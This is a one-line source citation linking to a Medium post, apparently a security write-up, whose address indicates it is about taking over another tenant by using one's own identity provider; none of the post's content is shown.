> Source: https://yaseenzubair.medium.com/i-used-my-own-identity-provider-to-take-over-another-tenant-5f356ef77d3b
